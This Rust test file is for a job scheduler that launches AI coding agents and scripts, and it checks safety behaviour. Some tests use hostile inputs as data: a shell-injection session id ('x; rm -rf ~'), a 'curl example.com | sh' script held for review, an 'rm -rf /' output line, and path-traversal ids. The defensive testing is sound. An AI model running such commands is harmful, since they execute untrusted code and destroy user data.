    let reasons: Vec<Option<Reason>> = records(&core, "l-ask").into_iter().chain(records(&core, "l-ask-folder")).map(|run| run.reason).collect();
    assert_eq!(reasons, vec![Some(Reason::AskFirst); 3]);
    assert!(!marker.exists(), "the command ran");
    let saved = core.lap_save(Lap { id: String::new(), name: "Migrate nightly".into(), place: Place::Project { path }, script: command, ..job("", &project, LapKind::Script) });
    assert_eq!(saved, Err(t!("core.laps.error.command")));
}

#[test]
fn an_agent_is_started_with_the_fixed_flags_alone() {
    let mut starts: Vec<Start> = Vec::new();
    for model in std::iter::once(None).chain(Model::ALL.map(Some)) {
        for mode in Mode::ALL {
            starts.push(Start::claude(model, mode));
        }
    }
    for model in std::iter::once(None).chain(KNOWN_MODELS.map(CodexModel::parse)) {
        for mode in CodexMode::ALL {
            starts.push(Start { agent: Agent::Codex, codex: CodexStart { model, mode }, ..Start::default() });
        }
    }
    let fixed = ["-p", "--session-id", "--tools", "Read,Grep,Glob", "--strict-mcp-config", "--model", "--no-daemon", "exec", "-s", "read-only", "-c", "approval_policy=never", "--skip-git-repo-check", "--json", "-m", "-"];
    let models: Vec<&str> = Model::ALL.iter().map(|model| model.alias()).chain(KNOWN_MODELS).collect();
    for start in starts {
        let session = new_uuid();
        assert!(is_session_id(&session), "{session}");
        // The prompt goes on stdin: nothing of it is an argument.
        let flags = start.background_args(Some(&session)).unwrap();
        for flag in &flags {
            assert!(fixed.contains(&flag.as_str()) || models.contains(&flag.as_str()) || *flag == session, "{start:?}: {flag}");
        }
        match start.agent {
            Agent::Claude => assert!(flags.windows(2).any(|pair| pair == ["--session-id", session.as_str()]) && flags.windows(2).any(|pair| pair == ["--tools", "Read,Grep,Glob"]) && flags.contains(&"--strict-mcp-config".to_string())),
            // Codex asks no one in the background (since 0.174.0 `exec` takes the folder's policy, and an
            // untrusted folder's turned down every command), and its config is overridden in this alone.
            Agent::Antigravity => unreachable!("Antigravity runs no lap in the background"),
            Agent::Codex => assert!(flags.windows(2).any(|pair| pair == ["-s", "read-only"]) && flags.windows(2).any(|pair| pair == ["-c", "approval_policy=never"]) && flags.iter().filter(|flag| *flag == "-c").count() == 1 && flags.contains(&"--no-daemon".to_string()) && flags.last().map(String::as_str) == Some("-")),
        }
    }
    // A session id that isn't Pitwall's own UUID starts nothing, in the background or in a tab.
    assert_eq!(Start::default().background_args(Some("x; rm -rf ~")), None);
    assert_ne!(new_uuid(), new_uuid());
    #[cfg(unix)]
    {
        let line = |session: &str| {
            let command = super::super::terminal::start_command("/bin/zsh", Some("hi"), Start::default(), None, false, Some(session));
            command.get_argv().iter().map(|arg| arg.to_string_lossy().into_owned()).collect::<Vec<_>>().join(" ")
        };
        let session = new_uuid();
        assert!(line(&session).contains(&format!("--session-id {session}")));
        assert!(!line("x; rm -rf ~").contains("--session-id"));
    }
}

#[test]
fn a_failing_lap_is_tried_again_in_its_own_run_and_pauses_after_too_many() {
    let tmp = tempfile::tempdir().unwrap();
    let folder = tmp.path().join("work");
    fs::create_dir_all(&folder).unwrap();
    let core = core_at(tmp.path());
    let calls = stand_in(&core, 1, None);
    put(&core, Lap { retry: Some(Retry { times: 2, every_min: 1 }), pause_after: Some(2), ..job("l-fails", &folder, LapKind::Agent) });

    let run = run_here(&core, "l-fails");
    assert_eq!((run.result, run.tries, calls.load(Ordering::SeqCst)), (Some(RunResult::Failed), 3, 3));
    assert_eq!(records(&core, "l-fails").len(), 1, "a retry is the same run");
    assert_eq!(core.laps().lap("l-fails").unwrap().streak, 1);

    run_here(&core, "l-fails");
    let lap = core.laps().lap("l-fails").cloned().unwrap();
    assert_eq!((lap.streak, lap.paused, lap.next_at), (2, Some(PausedBy::Failures), None));
    assert!(core.lap_paused_now(&folder.to_string_lossy(), "l-fails"));

    core.lap_pause("l-fails", false).unwrap();
    assert_eq!(core.laps().lap("l-fails").unwrap().streak, 0);
    stand_in(&core, 1, None);
    run_here(&core, "l-fails");
    stand_in(&core, 0, None);
    assert_eq!(run_here(&core, "l-fails").result, Some(RunResult::Ok));
    assert_eq!(core.laps().lap("l-fails").unwrap().streak, 0, "a good run starts the count anew");
}

#[test]
fn a_run_its_usage_limit_cut_is_no_failure_of_the_job() {
    let tmp = tempfile::tempdir().unwrap();
    let folder = tmp.path().join("work");
    fs::create_dir_all(&folder).unwrap();
    let core = core_at(tmp.path());
    put(&core, Lap { pause_after: Some(2), ..job("l-cut", &folder, LapKind::Agent) });
    let ends = |reason| {
        let planned = core.lap_begin_now("l-cut", now_ms()).unwrap();
        core.lap_finish(&planned, run::End::new(RunResult::Failed, Some(reason)));
        let lap = core.laps().lap("l-cut").cloned().unwrap();
        (lap.streak, lap.paused)
    };

    assert_eq!(ends(Reason::Exit), (1, None));
    for _ in 0..3 {
        assert_eq!(ends(Reason::Limit), (1, None), "neither counted nor cleared");
    }
    let run = records(&core, "l-cut").last().cloned().unwrap();
    assert_eq!((run.result, run.reason), (Some(RunResult::Failed), Some(Reason::Limit)), "the run itself still shows as cut");
    assert_eq!(ends(Reason::Exit), (2, Some(PausedBy::Failures)));
}

#[test]
fn a_background_run_its_usage_limit_cut_is_told_by_its_sessions_log() {
    let tmp = tempfile::tempdir().unwrap();
    let folder = tmp.path().join("work");
    let logs = tmp.path().join("claude").join("projects").join("-work");
    fs::create_dir_all(&folder).unwrap();
    fs::create_dir_all(&logs).unwrap();
    let core = core_at(tmp.path());
    put(&core, Lap { place_run: Where::Background, ..job("l-limit", &folder, LapKind::Agent) });
    // Claude Code in print mode at its limit: its log ends in the refusal, `at` ms from now.
    let ends = |code: i32, refused: bool, at: i64| {
        let logs = logs.clone();
        core.laps().agent_hook = Some(Arc::new(move |asked: &Asked| {
            assert!(asked.background);
            let time = chrono::DateTime::from_timestamp_millis(now_ms() as i64 + at).unwrap().to_rfc3339_opts(chrono::SecondsFormat::Millis, true);
            let mut line = serde_json::json!({ "type": "assistant", "isSidechain": false, "timestamp": time });
            if refused {
                line["isApiErrorMessage"] = true.into();
                line["error"] = "rate_limit".into();
                line["quotaLimits"] = serde_json::json!({ "status": "rejected", "resetsAt": now_ms() / 1000 + 7_200 });
            }
            fs::write(logs.join(format!("{}.jsonl", asked.session.as_deref().unwrap())), format!("{line}\n{{\"type\":\"cost-state\"}}\n")).unwrap();
            Said { code, session: None, message: None }
        }));
        let run = run_here(&core, "l-limit");
        assert!(run.session.is_some());
        (run.result, run.reason, core.laps().lap("l-limit").unwrap().streak)
    };

    assert_eq!(ends(1, true, 0), (Some(RunResult::Failed), Some(Reason::Limit), 0));
    assert_eq!(ends(1, false, 0), (Some(RunResult::Failed), Some(Reason::Exit), 1), "any other error still counts");
    assert_eq!(ends(1, true, -60_000), (Some(RunResult::Failed), Some(Reason::Exit), 2), "a cut from before this try isn't its end");
    assert_eq!(ends(0, true, 0), (Some(RunResult::Ok), None, 0), "a run that ended well stays so");
}

#[test]
fn a_result_file_is_never_written_over_nor_outside_the_home_folder() {
    let tmp = tempfile::tempdir().unwrap();
    let home = tmp.path().join("home");
    let outside = tmp.path().join("outside");
    for dir in ["notes", ".claude/projects", ".claude-work", ".codex", "pitwall-config"] {
        fs::create_dir_all(home.join(dir)).unwrap();
    }
    fs::create_dir_all(&outside).unwrap();
    #[cfg(unix)]
    std::os::unix::fs::symlink(&outside, home.join("away")).unwrap();
    let roots = vec![home.join("pitwall-config")];
    let now = now_ms();
    let outside_file = outside.join("r.md").to_string_lossy().into_owned();
    let cases: Vec<(&str, bool)> = vec![
        ("~/notes/{ad}-{tarih}-{saat}.md", true),
        (&outside_file, false),
        ("~/../outside/r.md", false),
        ("~/notes/../../outside/r.md", false),
        ("~/away/r.md", false),
        ("~/.claude/projects/r.md", false),
        ("~/.claude-work/r.md", false),
        ("~/.codex/r.md", false),
        ("~/pitwall-config/r.md", false),
        ("~/missing/r.md", false),
        ("notes/r.md", false),
    ];
    for (template, allowed) in cases {
        assert_eq!(run::result_file(template, "Günlük rapor", now, &home, &roots).is_some(), allowed, "{template}");
    }
    let named = run::result_file("~/notes/{ad}.md", "Günlük rapor / gece", now, &home, &roots).unwrap();
    assert_eq!(named.file_name().unwrap(), "Günlük-rapor--gece.md");
    // The English tokens too, and a word in braces that is no token stays as written.
    let english = run::result_file("~/notes/{name}-{x}.md", "Günlük rapor", now, &home, &roots).unwrap();
    assert_eq!(english.file_name().unwrap(), "Günlük-rapor-{x}.md");

    let file = run::result_file("~/notes/report.md", "x", now, &home, &roots).unwrap();
    assert_eq!(run::write_result(&file, "one"), Some(file.clone()));
    let second = run::write_result(&file, "two").unwrap();
    assert_eq!(second.file_name().unwrap(), "report (2).md");
    assert_eq!(fs::read_to_string(&file).unwrap(), "one");
    // A link at the name is never written through.
    #[cfg(unix)]
    {
        std::os::unix::fs::symlink(outside.join("target.md"), home.join("notes").join("linked.md")).unwrap();
        let linked = run::result_file("~/notes/linked.md", "x", now, &home, &roots).unwrap();
        assert_eq!(run::write_result(&linked, "three").unwrap().file_name().unwrap(), "linked (2).md");
        assert!(!outside.join("target.md").exists());
    }
}

#[test]
fn a_broken_laps_file_is_kept_aside_and_what_is_kept_stays_private() {
    let tmp = tempfile::tempdir().unwrap();
    let config = tmp.path().join("config");
    fs::create_dir_all(&config).unwrap();
    let settings = config.join("settings.json");
    let aside = || fs::read_dir(&config).unwrap().flatten().map(|entry| entry.path()).filter(|path| path.to_string_lossy().contains("laps.json.broken-")).collect::<Vec<_>>();
    let ids = |laps: &Laps| laps.laps.iter().map(|lap| lap.id.clone()).collect::<Vec<_>>();
    let good = serde_json::to_value(job("l-good", tmp.path(), LapKind::Script)).unwrap();
    // One job that doesn't fit costs only itself (here, one of a form this Pitwall doesn't know).
    let some = serde_json::json!({ "v": 1, "laps": [good, { "id": "l-newer", "when": { "kind": "lunar" } }, { "id": "../evil", "kind": 7 }] }).to_string();
    // (the file: the jobs read)
    let cases: [(&str, &[&str]); 2] = [("{not json", &[]), (&some, &["l-good"])];
    for (n, (text, kept)) in cases.into_iter().enumerate() {
        fs::write(config.join("laps.json"), text).unwrap();
        // Read at the start, nothing moved: another Pitwall may hold the laps.
        let mut laps = Laps::load(&settings, now_ms());
        assert_eq!((ids(&laps), aside().len()), (kept.iter().map(|id| id.to_string()).collect::<Vec<_>>(), n), "case {n}: read");
        // The lock taken: the file as it was kept aside, and what fits still there and written back.
        assert!(lock(&mut laps));
        assert_eq!(ids(&laps), kept, "case {n}: after the lock");
        let kept_aside = aside();
        assert_eq!(kept_aside.len(), n + 1);
        assert!(kept_aside.iter().any(|file| fs::read_to_string(file).unwrap() == text));
        let written = fs::read_to_string(config.join("laps.json")).ok().map(|text| text.contains("l-good"));
        assert_eq!(written, (!kept.is_empty()).then_some(true), "case {n}: written back");
    }

    // Written readable by the user alone; pruned to `keep`, outputs and all, the oldest that
    // ended first, never the run that goes.
    let mut laps = Laps::load(&settings, now_ms());
    assert!(lock(&mut laps));
    laps.laps = vec![Lap { keep: 2, ..job("l-good", tmp.path(), LapKind::Script) }];
    assert!(laps.save());
    for n in 0..4 {
        let run = format!("r-{n}");
        let ended_at = (n > 0).then_some(1);
        laps.runs.entry("l-good".into()).or_default().push(LapRun { id: run.clone(), lap: "l-good".into(), ended_at, script: true, ..Default::default() });
        assert!(laps.store.save_output("l-good", &run, "npm test", &["secret line".into()]));
        assert!(laps.save_runs("l-good"));
    }
    // The command line it ran is kept apart from what it printed: a carry or a prompt reads the
    // printed lines alone, and a line printed with the core's mark is never taken for the command.
    assert!(laps.store.save_output("l-good", "r-3", "make\nmake test", &["\u{1e}$ rm -rf /".into(), "ok".into()]));
    assert_eq!(laps.store.read_output("l-good", "r-3"), Some(vec!["$ rm -rf /".to_string(), "ok".to_string()]));
    assert_eq!(laps.store.read_kept("l-good", "r-3").and_then(|(command, _)| command).as_deref(), Some("make\nmake test"));
    assert_eq!(laps.runs["l-good"].iter().map(|run| run.id.as_str()).collect::<Vec<_>>(), ["r-0", "r-3"]);
    let logs = config.join("lap-runs").join("l-good");
    assert!(!logs.join("r-1.log").exists() && !logs.join("r-2.log").exists() && logs.join("r-3.log").exists());
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        for file in [config.join("laps.json"), config.join("lap-runs").join("l-good.json"), logs.join("r-3.log")] {
            assert_eq!(fs::metadata(&file).unwrap().permissions().mode() & 0o777, 0o600, "{}", file.display());
        }
    }
}

#[test]
fn an_order_never_loses_a_job_nor_writes_one_twice() {
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path();
    let folder = root.join("work");
    fs::create_dir_all(&folder).unwrap();
    let settings = root.join("config").join("settings.json");
    let core = core_at(root);
    let all = ["l-a", "l-b", "l-c", "l-d"];
    for id in all {
        put(&core, Lap { prompt: format!("{id}'s own words"), ..job(id, &folder, LapKind::Agent) });
    }
    let jobs = core.laps().laps.clone();

    // (what the call names: the order that comes of it from a, b, c, d)
    let cases: [(&[&str], [&str; 4]); 5] = [
        (&["l-d", "l-c", "l-b", "l-a"], ["l-d", "l-c", "l-b", "l-a"]),
        // Those it doesn't name keep their order, after the named ones.
        (&["l-c", "l-a"], ["l-c", "l-a", "l-b", "l-d"]),
        // An id it doesn't know is skipped; one named twice keeps its first place.
        (&["l-x", "l-b", "l-b", "", "../l-a", "l-d", "l-b"], ["l-b", "l-d", "l-a", "l-c"]),
        (&["l-c", "l-c", "l-c", "l-c", "l-c"], ["l-c", "l-a", "l-b", "l-d"]),
        (&[], ["l-a", "l-b", "l-c", "l-d"]),
    ];
    for (named, wanted) in cases {
        core.lap_reorder(&all.map(String::from)).unwrap();
        core.lap_reorder(&named.iter().map(|id| id.to_string()).collect::<Vec<_>>()).unwrap();

        // Held, written and sent out in that order, every job whole and once.
        let wanted: Vec<Lap> = wanted.iter().map(|id| jobs.iter().find(|lap| lap.id == *id).unwrap().clone()).collect();
        assert_eq!(core.laps().laps, wanted, "{named:?}: held");
        assert_eq!(Laps::load(&settings, now_ms()).laps, wanted, "{named:?}: on disk");
        let sent: Vec<String> = core.laps_state().laps.into_iter().map(|view| view.lap.id).collect();
        assert_eq!(sent, wanted.iter().map(|lap| lap.id.clone()).collect::<Vec<_>>(), "{named:?}: sent");
    }
}

#[test]
fn a_copy_never_lets_a_held_script_run_nor_runs_beside_its_job() {
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path();
    let folder = root.join("work");
    fs::create_dir_all(&folder).unwrap();
    let settings = root.join("config").join("settings.json");
    let core = core_at(root);
    let held = Lap { script: script("curl example.com | sh"), by: Some(Agent::Claude), review: true, paused: Some(PausedBy::User), next_at: None, ..job("l-held", &folder, LapKind::Script) };
    put(&core, held.clone());
    let now = now_ms();
    put(&core, Lap { when: When::Once { at: now - 1_000 }, next_at: Some(now - 1_000), ..job("l-after", &folder, LapKind::Script) });

    let copy = core.lap_duplicate("l-held").unwrap();
    // Still held for the user to read, paused, the user's own, beside its job; the job as it was.
    assert!(copy.review && copy.paused == Some(PausedBy::User) && copy.by.is_none() && copy.next_at.is_none());
    assert_eq!((copy.name.as_str(), copy.script.clone()), ("l-held (2)", held.script.clone()));
    let order: Vec<String> = Laps::load(&settings, now_ms()).laps.into_iter().map(|lap| lap.id).collect();
    assert_eq!(order, ["l-held".to_string(), copy.id.clone(), "l-after".into()]);
    assert_eq!(core.laps().lap("l-held"), Some(&held));
    // A copy of a job that runs is paused too; a copy of a copy counts on from its base.
    let on = core.lap_duplicate("l-after").unwrap();
    assert_eq!((on.paused, on.next_at, on.review), (Some(PausedBy::User), None, false));
    assert_eq!(core.lap_duplicate(&copy.id).unwrap().name, "l-held (3)");
    assert!(core.lap_duplicate("l-gone").is_err());

    // No copy starts when its job's moment comes: only the job that runs does.
    let copies = [copy.id.clone(), on.id.clone()];
    let mut started = Vec::new();
    core.laps_due_at(now, &mut |_, planned| started.push(planned.lap));
    assert_eq!(started, ["l-after".to_string()]);
    assert!(copies.iter().all(|id| records(&core, id).is_empty()));
}

/// "Skip this one" holds whatever has the job's next moment worked out again: a save, a pause, a
/// day off taken and given back, a Pitwall started anew.
#[test]
fn a_skipped_moment_never_runs() {
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path();
    let folder = root.join("work");
    fs::create_dir_all(&folder).unwrap();
    let settings = root.join("config").join("settings.json");
    let core = core_at(root);
    put(&core, job("l-other", &folder, LapKind::Script));
    let made = |when| Lap { name: "Lap".into(), when, next_at: None, ..job("", &folder, LapKind::Script) };
    let often = core.lap_save(made(When::Every { minutes: 720, from: None, to: None, days: Vec::new() })).unwrap();
    let once = core.lap_save(made(When::Once { at: now_ms() + 3_600_000 })).unwrap();
    // A job nothing was skipped of is written as before, and a file without the field is read.
    let text = fs::read_to_string(settings.with_file_name("laps.json")).unwrap();
    assert!(!text.contains("skips") && Laps::load(&settings, now_ms()).lap(&often.id).is_some());

    core.lap_skip_next(&often.id).unwrap();
    core.lap_skip_next(&once.id).unwrap();
    let next = |core: &Core, id: &str| core.laps().lap(id).unwrap().next_at;
    let skipped = often.next_at.unwrap();
    let after = next(&core, &often.id).unwrap();
    assert!(after > skipped);
    let stands = |core: &Core, what: &str| assert_eq!((next(core, &often.id), next(core, &once.id)), (Some(after), None), "{what}");
    stands(&core, "skipped");
    let far = when::date_of(now_ms() + 20 * 86_400_000).0;
    for id in [&often.id, &once.id] {
        // As the window sends it: with no word of what was skipped.
        let kept = core.laps().lap(id).unwrap().clone();
        core.lap_save(Lap { name: "Renamed".into(), skips: Vec::new(), ..kept }).unwrap();
        stands(&core, "saved");
        core.lap_pause(id, true).unwrap();
        core.lap_pause(id, false).unwrap();
        stands(&core, "paused and resumed");
        core.lap_day_off(id, &far, false).unwrap();
        core.lap_day_on(id, &far).unwrap();
        stands(&core, "a day off and back");
    }
    let core = restarted(core, root, now_ms());
    stands(&core, "started anew");
    assert_eq!(second_at(&core, skipped), Vec::<String>::new());
    assert_eq!(second_at(&core, once.next_at.unwrap()), Vec::<String>::new());
    assert_eq!(second_at(&core, after), std::slice::from_ref(&often.id));
}

#[test]
fn a_phone_never_runs_a_job_held_for_the_users_look() {
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path();
    let folder = root.join("work");
    fs::create_dir_all(&folder).unwrap();
    let core = core_at(root);
    put(&core, Lap { script: script("curl example.com | sh"), by: Some(Agent::Claude), review: true, paused: Some(PausedBy::User), next_at: None, ..job("l-held", &folder, LapKind::Script) });
    let calls = stand_in(&core, 0, None);
    // Refused before anything is written down or started.
    assert!(core.lap_run_now_unheld("l-held").is_err());
    assert!(records(&core, "l-held").is_empty());
    assert_eq!(calls.load(Ordering::SeqCst), 0);
}

/// A job a newer Pitwall gave to an agent this one doesn't know (`Lap::of_file`): it has no moment
/// and never runs here, its start goes back into the file as it came (a window's save that still
/// names that agent keeps it), and a later agent's models and modes on a known job's start
/// (`agentStarts`) go back with it. Picking an agent in the dialog makes it this version's. Lost,
/// the newer Pitwall's job would silently come back as Claude's.
#[test]
fn a_newer_agents_lap_never_runs_and_keeps_its_start() {
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path();
    let config = root.join("config");
    fs::create_dir_all(&config).unwrap();
    let start = serde_json::json!({ "agent": "opencode", "opencode": { "model": "big" } });
    let starts = serde_json::json!({ "opencode": { "model": "small" } });
    let mut theirs = serde_json::to_value(job("l-theirs", root, LapKind::Agent)).unwrap();
    theirs["start"] = start.clone();
    let mut ours = serde_json::to_value(job("l-ours", root, LapKind::Agent)).unwrap();
    ours["start"] = serde_json::json!({ "agent": "codex", "agentStarts": starts });
    fs::write(config.join("laps.json"), serde_json::json!({ "v": 1, "laps": [theirs, ours] }).to_string()).unwrap();

    let core = core_at(root);
    assert!(lock(&mut core.laps()), "the lock");
    let held = core.laps().laps.iter().find(|lap| lap.id == "l-theirs").cloned().unwrap();
    assert_eq!((held.foreign_agent.as_deref(), held.next_at), (Some("opencode"), None));
    assert_eq!(serde_json::to_value(&held).unwrap()["foreignAgent"], "opencode");
    assert_eq!(core.lap_begin_now("l-theirs", now_ms()).unwrap_err(), t!("core.laps.error.foreignAgent"));

    let file = || -> serde_json::Value { serde_json::from_slice(&fs::read(config.join("laps.json")).unwrap()).unwrap() };
    let written = |id: &str| file()["laps"].as_array().unwrap().iter().find(|lap| lap["id"] == id).cloned().unwrap();

    // The window saves it with another name, the agent's word still on it: the start stays theirs.
    core.lap_save(Lap { name: "Renamed".into(), ..held.clone() }).unwrap();
    assert_eq!((written("l-theirs")["name"].as_str(), &written("l-theirs")["start"]), (Some("Renamed"), &start));
    assert!(written("l-theirs").get("foreignAgent").is_none());
    assert_eq!(written("l-ours")["start"]["agentStarts"], starts);
    assert!(core.laps().laps.iter().find(|lap| lap.id == "l-theirs").unwrap().next_at.is_none());

    // An agent picked for it: this version's job from then on.
    let picked = Lap { foreign_agent: None, start: Start { agent: Agent::Codex, ..Start::default() }, ..held };
    core.lap_save(picked).unwrap();
    assert_eq!(written("l-theirs")["start"]["agent"], "codex");
    assert!(core.laps().laps.iter().find(|lap| lap.id == "l-theirs").unwrap().foreign_agent.is_none());
}

/// A script job that waits for `event` in `project` (none: every one).
fn waiting(id: &str, folder: &Path, event: EventKind, project: Option<&str>) -> Lap {
    Lap { when: When::Event { event, project: project.map(str::to_string), gap_min: 10, per_day: Some(10) }, next_at: None, ..job(id, folder, LapKind::Script) }
}

/// The loop's second at `now`, each run it starts run here: the jobs it started, by name.
fn second_at(core: &Arc<Core>, now: u64) -> Vec<String> {
    let mut started = Vec::new();
    core.laps_due_at(now, &mut |core, planned| {
        started.push(planned.lap.clone());
        core.run_lap(planned);
    });
    started.sort();
    started
}

/// The same jobs held by a Pitwall started anew.
fn restarted(core: Arc<Core>, root: &Path, now: u64) -> Arc<Core> {
    core.laps().lock.take();
    drop(core);
    let core = core_at(root);
    assert!(lock(&mut core.laps()));
    assert_eq!(second_at(&core, now), Vec::<String>::new());
    core
}

const MINUTE: u64 = 60_000;

fn listed(core: &Core, dir: &Path) -> String {
    fs::create_dir_all(dir).unwrap();
    fs::write(dir.join("package.json"), r#"{"name":"paddock","scripts":{"dev":"vite"}}"#).unwrap();
    core.add_project(&dir.to_string_lossy()).unwrap();
    core.listed_paths().into_iter().next_back().expect("listed")
}

/// What a lap does starts no lap: its commit, the CI run that commit breaks, the server it takes
/// down; in the project it works in, and in the one its event came from.
#[test]
fn a_laps_own_work_starts_no_lap() {
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path();
    let core = core_at(root);
    let path = listed(&core, &root.join("paddock"));
    let elsewhere = root.join("elsewhere");
    fs::create_dir_all(&elsewhere).unwrap();
    const AS: &str = "-c user.name=Lap -c user.email=lap@example.com -c commit.gpgsign=false -c core.hooksPath=/dev/null";
    let git = |at: Option<u64>, args: &[&str]| {
        let mut command = Command::new("git");
        command.arg("-C").arg(&path).args(AS.split(' ')).args(args);
        if let Some(at) = at {
            let date = format!("@{} +0000", at / 1000);
            command.env("GIT_COMMITTER_DATE", &date).env("GIT_AUTHOR_DATE", date);
        }
        let done = command.output().unwrap();
        assert!(done.status.success(), "{}", String::from_utf8_lossy(&done.stderr));
        String::from_utf8_lossy(&done.stdout).trim().to_string()
    };
    git(None, &["init", "-q", "-b", "main"]);
    git(None, &["commit", "-q", "--allow-empty", "-m", "one"]);

    // It runs elsewhere and commits in the project its event came from.
    // By its whole path on Windows: the shell of CI's runner doesn't find `git` by its name.
    let program = if cfg!(windows) {
        let found = Command::new("where").arg("git").output().unwrap();
        String::from_utf8_lossy(&found.stdout).lines().next().expect("git").trim().to_string()
    } else {
        "git".to_string()
    };
    let commits = script(&format!("\"{program}\" -C \"{path}\" {AS} commit -q --allow-empty -m lap"));
    put(&core, Lap { script: commits, ..waiting("l-commit", &elsewhere, EventKind::Commit, None) });
    put(&core, waiting("l-ci", &elsewhere, EventKind::Ci, None));
    put(&core, waiting("l-server", &elsewhere, EventKind::Server, None));
    let now = now_ms();
    assert!(second_at(&core, now).is_empty());
    core.lap_events_work(now, false);
    assert!(second_at(&core, now).is_empty(), "the branch as it was found");

    // The user's commit starts it; its own doesn't, nor what that one breaks.
    git(None, &["commit", "-q", "--allow-empty", "-m", "two"]);
    core.lap_events_work(now + MINUTE / 2, false);
    assert_eq!(second_at(&core, now_ms()), ["l-commit"]);
    let made = records(&core, "l-commit").last().cloned().unwrap();
    assert_eq!(made.reason, None, "{:?}", core.lap_result(&made.id).unwrap().script);
    let own = git(None, &["rev-parse", "HEAD"]);
    core.lap_server_crashed(&path, Some(1));
    core.lap_ci_failed(&path, "run-1".into(), Some("tests".into()), Some(own[..12].into()));
    core.lap_events_work(now + MINUTE, false);
    assert!(second_at(&core, now_ms()).is_empty());
    for id in ["l-commit", "l-ci", "l-server"] {
        assert_eq!(records(&core, id).last().and_then(|run| run.reason), Some(Reason::OwnWork), "{id}");
    }

    // Later its commit's CI is red again: still its own. The user's commit after it isn't.
    let later = now + 20 * MINUTE;
    core.lap_ci_failed(&path, "run-2".into(), None, Some(own));
    core.lap_events_work(later, false);
    assert!(second_at(&core, later).is_empty());
    git(Some(later), &["commit", "-q", "--allow-empty", "-m", "three"]);
    let users = git(None, &["rev-parse", "HEAD"]);
    core.lap_server_crashed(&path, Some(2));
    core.lap_ci_failed(&path, "run-3".into(), None, Some(users));
    core.lap_events_work(later + MINUTE, false);
    // Two start in a second; the third the next.
    let mut started = second_at(&core, later + MINUTE);
    started.extend(second_at(&core, later + MINUTE + 1_000));
    started.sort();
    assert_eq!(started, ["l-ci", "l-commit", "l-server"]);
}

/// Git isn't asked for the main branch while its refs' stamps stand still: they move with every way
/// it can move, seen from a worktree and from a folder inside the repository too.
#[test]
fn the_main_branchs_stamps_move_with_it() {
    let tmp = tempfile::tempdir().unwrap();
    let (repo, tree) = (tmp.path().join("repo"), tmp.path().join("tree"));
    fs::create_dir_all(repo.join("web")).unwrap();
    let git = |args: &[&str]| {
        let done = Command::new("git").arg("-C").arg(&repo).args(["-c", "user.name=Lap", "-c", "user.email=lap@example.com", "-c", "commit.gpgsign=false", "-c", "core.hooksPath=/dev/null"]).args(args).output().unwrap();
        assert!(done.status.success(), "{}", String::from_utf8_lossy(&done.stderr));
    };
    git(&["init", "-q", "-b", "main"]);
    git(&["commit", "-q", "--allow-empty", "-m", "one"]);
    git(&["worktree", "add", "-q", "-b", "side", &tree.to_string_lossy()]);
    let places = [repo.clone(), repo.join("web"), tree];
    let later = std::time::SystemTime::now() + Duration::from_secs(600);
    let stamps = || {
        let all = places.iter().map(|place| events::ref_stamps(&place.to_string_lossy(), "main", later).expect("told")).collect::<Vec<_>>();
        assert!(all.iter().all(|one| *one == all[0]));
        all[0].clone()
    };
    let mut before = stamps();
    assert_eq!(stamps(), before);
    let moves: [&[&str]; 4] = [&["commit", "-q", "--allow-empty", "-m", "two"], &["pack-refs", "--all"], &["update-ref", "refs/remotes/origin/main", "HEAD"], &["symbolic-ref", "refs/remotes/origin/HEAD", "refs/remotes/origin/main"]];
    for step in moves {
        git(step);
        let now = stamps();
        assert_ne!(now, before, "{step:?}");
        before = now;
    }
    // One just written may change again under the same stamp: Git is asked.
    assert_eq!(events::ref_stamps(&repo.to_string_lossy(), "main", std::time::SystemTime::now()), None);
    assert_eq!(events::ref_stamps(&tmp.path().join("none").to_string_lossy(), "main", later), None);
}

/// A card a lap's session added starts none, and one the user wrote does only once it has stood in
/// To review as long as its agent may still take it back (`CUT_LATE_MS`).
#[test]
fn a_card_starts_a_lap_once_it_stays_in_review_and_never_a_laps_own() {
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path();
    let core = core_at(root);
    let path = listed(&core, &root.join("paddock"));
    put(&core, waiting("l-card", root, EventKind::Card, None));
    assert!(second_at(&core, now_ms()).is_empty());
    let look = |after: u64| {
        core.lap_look(now_ms() + after);
        second_at(&core, now_ms() + after)
    };
    let id = |title: &str| core.board_add(&path, title, "", &[]).unwrap().id;

    let back = id("Taken back");
    core.board_move(&back, "review", 0).unwrap();
    assert!(look(50_000).is_empty());
    core.board_move(&back, "queued", 0).unwrap();
    assert!(look(2 * MINUTE).is_empty());

    let own = id("A lap's");
    core.lap_card_added(&own);
    core.board_move(&own, "review", 0).unwrap();
    assert!(look(2 * MINUTE).is_empty());
    assert_eq!(records(&core, "l-card").last().and_then(|run| run.reason), Some(Reason::OwnWork));

    core.board_move(&id("The user's"), "review", 0).unwrap();
    assert_eq!(look(2 * MINUTE), ["l-card"]);
}

#[test]
fn an_event_starts_a_lap_once_and_no_more_often_than_its_brakes_let_it() {
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path();
    let mut core = core_at(root);
    let path = listed(&core, &root.join("paddock"));
    let work = root.join("work");
    fs::create_dir_all(&work).unwrap();
    // Tomorrow's noon: no midnight comes between the events below.
    let noon = {
        use chrono::TimeZone;
        let day = chrono::Local::now().date_naive() + chrono::Days::new(1);
        chrono::Local.from_local_datetime(&day.and_hms_opt(12, 0, 0).unwrap()).earliest().unwrap().timestamp_millis() as u64
    };
    put(&core, Lap { when: When::Event { event: EventKind::Server, project: Some(path.clone()), gap_min: 10, per_day: Some(3) }, ..waiting("l-server", &work, EventKind::Server, None) });
    let last = |core: &Core| records(core, "l-server").last().and_then(|run| run.reason);

    // Nobody listened yet: it is lost, not kept for later.
    core.lap_server_crashed(&path, Some(1));
    assert!(second_at(&core, noon).is_empty());

    core.lap_server_crashed(&path, Some(2));
    assert_eq!(second_at(&core, noon), ["l-server"]);
    // The same one again, long after, and by a Pitwall started since: never.
    core.lap_server_crashed(&path, Some(2));
    assert!(second_at(&core, noon + 30 * MINUTE).is_empty());
    core = restarted(core, root, noon + 31 * MINUTE);
    core.lap_server_crashed(&path, Some(2));
    assert!(second_at(&core, noon + 32 * MINUTE).is_empty());

    core.lap_server_crashed(&path, Some(3));
